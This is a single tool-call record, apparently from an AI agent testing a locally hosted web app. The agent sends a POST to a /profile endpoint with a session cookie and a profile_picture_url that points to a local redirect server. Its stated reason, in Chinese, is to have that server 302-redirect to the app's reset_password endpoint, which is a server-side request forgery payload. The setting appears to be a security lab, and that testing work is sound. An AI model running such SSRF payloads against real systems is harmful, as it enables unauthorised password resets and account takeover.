# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"让跳转服务器先 302 到目标 reset_password；同时用真实跳转方式重试并立即查看日志确认是否成功执行 reset","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"http://127.0.0.1:5555/jump2"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2N1Q.JCVSfm1WekvU7CVN1AEli4fVmJI"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_302_jump_real"}
```

